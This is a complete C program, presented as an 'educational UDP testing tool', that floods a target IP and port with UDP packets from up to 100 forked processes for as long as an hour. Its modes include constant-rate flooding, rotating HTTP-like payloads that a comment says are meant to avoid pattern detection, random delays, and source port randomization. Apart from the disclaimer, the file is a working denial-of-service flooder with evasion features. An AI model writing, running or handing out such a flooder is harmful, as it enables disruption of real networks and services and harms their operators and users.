#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>
#include <time.h>
#include <errno.h>
#include <signal.h>

#define MAX_PAYLOAD_SIZE 1024
#define MIN_PORT 1024
#define MAX_PORT 65535

void usage() {
    printf("Educational UDP Testing Tool - For authorized security research only\n");
    printf("Usage: ./udp_educational <target_ip> <target_port> <duration> <threads> <mode>\n");
    printf("Modes:\n");
    printf("  1 - Constant rate flood\n");
    printf("  2 - Varied payloads\n");
    printf("  3 - Random delays\n");
    printf("  4 - Source port randomization\n");
    printf("  5 - Protocol simulation\n");
    printf("Example: ./udp_educational 192.168.1.100 80 30 10 2\n");
    exit(1);
}

// Signal handler for clean exit
void handle_signal(int sig) {
    printf("\nInterrupted. Exiting cleanly...\n");
    exit(0);
}

// Create socket with random source port
int create_socket_with_random_port() {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        perror("Socket creation failed");
        return -1;
    }

    // Bind to a random source port
    struct sockaddr_in local_addr;
    memset(&local_addr, 0, sizeof(local_addr));
    local_addr.sin_family = AF_INET;
    local_addr.sin_addr.s_addr = htonl(INADDR_ANY);
    local_addr.sin_port = htons(MIN_PORT + (rand() % (MAX_PORT - MIN_PORT)));
    
    if (bind(sock, (struct sockaddr *)&local_addr, sizeof(local_addr)) < 0) {
        close(sock);
        return -1;
    }
    
    return sock;
}

// Generate varied payload to avoid pattern detection
void generate_varied_payload(char *payload, size_t size, int counter) {
    const char *user_agents[] = {
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "curl/7.68.0",
        "Wget/1.20.3"
    };
    
    const char *paths[] = {
        "/index.html",
        "/api/v1/users",
        "/static/style.css",
        "/images/logo.png",
        "/data.json"
    };
    
    int ua_index = counter % (sizeof(user_agents) / sizeof(user_agents[0]));
    int path_index = counter % (sizeof(paths) / sizeof(paths[0]));
    
    snprintf(payload, size, 
             "GET %s HTTP/1.1\r\n"
             "Host: example.com\r\n"
             "User-Agent: %s\r\n"
             "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
             "Connection: keep-alive\r\n"
             "Cache-Control: max-age=0\r\n\r\n",
             paths[path_index], user_agents[ua_index]);
}

// Simulate different protocols
void simulate_protocol(int sock, struct sockaddr_in *server_addr, int counter) {
    char payload[MAX_PAYLOAD_SIZE];
    int protocol_type = counter % 4;
    
    switch (protocol_type) {
        case 0: // DNS-like
            snprintf(payload, sizeof(payload), 
                     "%d.example.com IN A ?\n", counter);
            break;
        case 1: // HTTP-like
            snprintf(payload, sizeof(payload),
                     "GET /test%d.html HTTP/1.1\r\nHost: example.com\r\n\r\n", counter);
            break;
        case 2: // Custom protocol
            snprintf(payload, sizeof(payload),
                     "REQ:%d:STATUS:CHECK:%ld", counter, time(NULL));
            break;
        case 3: // Random bytes
            for (int i = 0; i < sizeof(payload) - 1; i++) {
                payload[i] = 'A' + (rand() % 26);
            }
            payload[sizeof(payload) - 1] = '\0';
            break;
    }
    
    sendto(sock, payload, strlen(payload), 0, 
           (struct sockaddr *)server_addr, sizeof(*server_addr));
}

void educational_test(char *ip, int port, int duration, int mode) {
    int sock;
    struct sockaddr_in server_addr;
    time_t endtime = time(NULL) + duration;
    int counter = 0;
    
    // Setup server address
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(port);
    
    if (inet_pton(AF_INET, ip, &server_addr.sin_addr) <= 0) {
        perror("Invalid address");
        exit(1);
    }
    
    // Create socket based on mode
    if (mode == 4) { // Source port randomization mode
        sock = create_socket_with_random_port();
        if (sock < 0) {
            fprintf(stderr, "Failed to create socket with random port\n");
            exit(1);
        }
    } else {
        sock = socket(AF_INET, SOCK_DGRAM, 0);
        if (sock < 0) {
            perror("Socket creation failed");
            exit(1);
        }
    }
    
    printf("Starting educational test with mode %d on %s:%d\n", mode, ip, port);
    
    while (time(NULL) <= endtime) {
        counter++;
        
        switch (mode) {
            case 1: // Constant rate
                {
                    char payload[MAX_PAYLOAD_SIZE];
                    memset(payload, 'A', sizeof(payload));
                    sendto(sock, payload, sizeof(payload), 0, 
                           (struct sockaddr *)&server_addr, sizeof(server_addr));
                    usleep(1000); // 1ms delay
                }
                break;
                
            case 2: // Varied payloads
                {
                    char payload[MAX_PAYLOAD_SIZE];
                    generate_varied_payload(payload, sizeof(payload), counter);
                    sendto(sock, payload, strlen(payload), 0, 
                           (struct sockaddr *)&server_addr, sizeof(server_addr));
                    usleep(5000 + (rand() % 10000)); // 5-15ms delay
                }
                break;
                
            case 3: // Random delays
                {
                    char payload[MAX_PAYLOAD_SIZE];
                    memset(payload, 'A' + (counter % 26), sizeof(payload));
                    sendto(sock, payload, sizeof(payload), 0, 
                           (struct sockaddr *)&server_addr, sizeof(server_addr));
                    usleep((rand() % 50 + 1) * 1000); // 1-50ms random delay
                }
                break;
                
            case 4: // Source port randomization (already handled in socket creation)
                {
                    char payload[128];
                    snprintf(payload, sizeof(payload), 
                             "Test packet %d from port %d", 
                             counter, MIN_PORT + (rand() % (MAX_PORT - MIN_PORT)));
                    sendto(sock, payload, strlen(payload), 0, 
                           (struct sockaddr *)&server_addr, sizeof(server_addr));
                    usleep(2000); // 2ms delay
                }
                break;
                
            case 5: // Protocol simulation
                simulate_protocol(sock, &server_addr, counter);
                usleep(3000 + (rand() % 7000)); // 3-10ms delay
                break;
                
            default:
                fprintf(stderr, "Invalid mode selected\n");
                close(sock);
                exit(1);
        }
    }
    
    close(sock);
    printf("Educational test completed for mode %d\n", mode);
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        usage();
    }
    
    // Setup signal handler for clean exit
    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);
    
    // Parse arguments
    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads = atoi(argv[4]);
    int mode = atoi(argv[5]);
    
    // Input validation
    if (port < 1 || port > 65535) {
        fprintf(stderr, "Invalid port number\n");
        exit(1);
    }
    
    if (duration < 1 || duration > 3600) {
        fprintf(stderr, "Duration must be between 1 and 3600 seconds\n");
        exit(1);
    }
    
    if (threads < 1 || threads > 100) {
        fprintf(stderr, "Threads must be between 1 and 100\n");
        exit(1);
    }
    
    if (mode < 1 || mode > 5) {
        fprintf(stderr, "Mode must be between 1 and 5\n");
        usage();
    }
    
    printf("=== Educational UDP Testing Tool ===\n");
    printf("Target: %s:%d\n", ip, port);
    printf("Duration: %d seconds\n", duration);
    printf("Threads: %d\n", threads);
    printf("Mode: %d\n", mode);
    printf("====================================\n");
    
    // Seed random number generator
    srand(time(NULL));
    
    // Create multiple processes for testing
    for (int i = 0; i < threads; i++) {
        pid_t pid = fork();
        if (pid < 0) {
            perror("Fork failed");
            exit(1);
        }
        if (pid == 0) {
            // Child process
            educational_test(ip, port, duration, mode);
            exit(0);
        }
    }
    
    // Wait for all child processes to complete
    for (int i = 0; i < threads; i++) {
        wait(NULL);
    }
    
    printf("All educational tests completed successfully\n");
    return 0;
}